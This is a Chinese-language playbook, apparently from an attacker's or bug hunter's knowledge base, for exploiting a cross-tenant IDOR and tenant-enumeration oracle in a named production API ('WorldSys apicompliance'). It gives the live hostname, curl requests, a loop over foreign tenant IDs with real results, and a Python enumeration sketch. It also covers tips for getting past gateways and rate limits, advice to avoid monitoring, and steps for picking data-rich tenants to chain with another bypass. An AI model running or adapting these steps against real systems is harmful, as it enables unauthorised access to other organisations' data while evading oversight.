# WorldSys apicompliance CheckOneSuscriptionManager 跨租户 tenantId 越权 + 租户存在性 oracle

同一产品的另一条主面（ChoReport `*Host` 方法缺租户过滤器、可跨租户读核查记录与下载 PDF）见知识库条目
`worldsys-apicompliance-choreport-tenant-isolation-bypass`。本条是**不同服务、不同机制**：租户 ID 由调用方在 query 里显式传入，服务端完全不校验归属。

## 指纹 / 前提

- ABP（ASP.NET Boilerplate）风格：`/api/TokenAuth/Authenticate`、`/api/services/app/<Service>/<Method>`，响应包 `{"result":...,"success":true}`
- 需要：**任意一个 WorldSys 租户的低权限 API 账号 JWT**（role=User 足够）
- 业务域与登录子域可能不同（`<tenant>.apicompliance.*` vs `worldsys.apicompliance.*`），业务调用统一走业务域
- 路径拼写是 `Suscription`（原文如此，不是 Subscription）

## 0. 变量

```
BIZ_HOST=worldsys.apicompliance.worldsysweb.com
JWT=<任一租户的低权限 accessToken>
MY_TENANT=<本方租户 id>
```

## 1. 确认令牌有效且身份属于某租户

```bash
curl -sS -k "https://$BIZ_HOST/api/services/app/Session/GetCurrentLoginInformations" \
  -H "Authorization: Bearer $JWT"
```

```json
200 {"result":{"user":{"userName":"<API_USER>"},
               "tenant":{"tenancyName":"<TENANCY>","id":<MY_TENANT>}}}
```

把 `result.tenant.id` 记下来，后面和 query 里的 tenantId 对比，这是越权的关键对照。

## 2. 本方基线（确定响应结构）

```bash
curl -sS -k "https://$BIZ_HOST/api/services/app/CheckOneSuscriptionManager/GetAlertBatchEvaluationSuscription?tenantId=$MY_TENANT" \
  -H "Authorization: Bearer $JWT"
```

```json
200 {"result":{"stopProcess":false,"maximoPorSuperar":false,"maximoSuperado":false,
               "consulasTope":0,"cantConsultas":0,"peopleToProcess":1}}
```

字段含义：`consulasTope`=查询额度上限、`cantConsultas`=已用次数、`peopleToProcess`=待处理人数、
`stopProcess`/`maximoSuperado`=是否已停服务/超额。

## 3. 跨租户读取（核心）

```bash
for t in 22 75 128 145 160 190 425 459 757; do
  sleep 2.1
  printf '== tenantId=%s ' "$t"
  curl -sS -k -w ' [%{http_code}]\n' \
    "https://$BIZ_HOST/api/services/app/CheckOneSuscriptionManager/GetAlertBatchEvaluationSuscription?tenantId=$t" \
    -H "Authorization: Bearer $JWT"
done
```

实测（调用方租户固定为 239，全部为 FOREIGN tenant）：

| tenantId | HTTP | consulasTope |
|---|---|---|
| 22 | 200 | 500 |
| 75 | 200 | 50 |
| 128 / 145 / 160 / 190 | 200 | 0 |
| 425 | 200 | 100 |
| 459 | 200 | 300 |
| 757 | 200 | 100 |
| 239（本方） | 200 | 0 |
| 5000 / 99999 | **404** | — |

每响应 228-230B，数值随 tenantId 变化 → 不是固定伪造/缓存。

## 4. 阴性对照：租户存在性 oracle

```bash
curl -sS -k -w '\n%{http_code}\n' \
  "https://$BIZ_HOST/api/services/app/CheckOneSuscriptionManager/GetAlertBatchEvaluationSuscription?tenantId=5000" \
  -H "Authorization: Bearer $JWT"
```

```json
404 {"result":null,"success":false,
     "error":{"code":0,"message":"No existe una instancia Tenant con id = 5000!"}}
```

- 真实租户 → 200；不存在租户 → 404 且 message **回显所查 ID**
- 因此可在整数空间上枚举有效 tenantId，误差为零（不会被“空数据”混淆）

## 5. 无鉴权对照

```bash
curl -sS -k -w '\n%{http_code}\n' \
  "https://$BIZ_HOST/api/services/app/CheckOneSuscriptionManager/GetAlertBatchEvaluationSuscription?tenantId=239"
# 401 {"error":{"message":"El usuario actual no ha iniciado sesión en la aplicación!"}}
```

说明性质是**租户隔离缺失（broken access control / cross-tenant IDOR）**，不是匿名未授权访问。

## 6. 批量枚举脚本要点

```python
# 伪代码：只读、限速、只记数值
tid_values = sorted(set(ids_from_choReport_history() | set(range(1, 1001))))
base = get_quota(MY_TENANT)
for tid in tid_values:
    time.sleep(2.1)
    code, body = fetch(f"/api/services/app/CheckOneSuscriptionManager/GetAlertBatchEvaluationSuscription?tenantId={tid}")
    if code == 200:
        rec(tid, body["result"]["consulasTope"], body["result"]["cantConsultas"],
            body["result"]["peopleToProcess"])
    elif code == 404 and "No existe una instancia Tenant" in body:
        continue          # 无效租户
    else:
        stop_on_403_429() # 风控/权限收敛，立即停
```

- tenantId 来源优先级：`ChoReport/GetCheckOneHistoryHost` 返回的 `items[].tenantId`（真实、直接）> 整数盲枚举
- 枚举结果用于**挑选后续目标**：`consulasTope` 大、`cantConsultas` 接近上限的租户往往有大量核查数据

## 判据

1. 用租户 A 的 JWT 请求 `tenantId=B`（B≠A）返回 **200 且字段有业务含义** → 跨租户读取成立。
2. 数值随 tenantId 变化（A→0、B→300 等），且不同 ID 不同 → 排除固定响应/伪造。
3. `tenantId` 不存在 → **404 + message 回显 ID** → oracle 成立。
4. 去掉 Authorization → 401 → 定性为租户隔离缺失，而非完全未授权。
5. 注意：`tenantId=<本方>` 也返回 200 是正常基线，真正的证据是 **FOREIGN tenantId 也 200**。

## 失败常见原因

- **401**：JWT 过期（ABP 默认 86400s）；或登录子域/业务子域混用。ABP 部分接口需 `Abp.TenantId` 头，**本端点不需要**，乱加反而可能串租户，先不加。
- **403**：账号被限制在更窄的视图，换另一个低权限账号复测。
- **404 但 message 不含 "No existe una instancia Tenant"**：命中了网关/WAF 默认 404，检查 Host 与路径拼写（`Suscription` 不是 `Subscription`）。
- **200 但字段全 0/null**：该租户确实未开通 CheckOne 配额，换 tenantId 再测，别误判漏洞不存在。
- **502 / 超时**：前置网关，带浏览器 UA + `Accept: application/json` 重试。
- **429**：降速至 ≥5s/请求或暂停，别硬刚。

## 注意

- 只读接口，不涉及数据写入，取证成本低；但仍建议限速，避免他租户配额接口被监控。
- 返回的只是配额/状态数字，不含 PII；但在报告中仍应按“跨租户数据访问”定性，不要写成“公开信息”。
- 与 ChoReport 面组合使用时，先用本端点挑租户，再针对性调用该租户的 `*Host` 方法，可显著减少无效请求。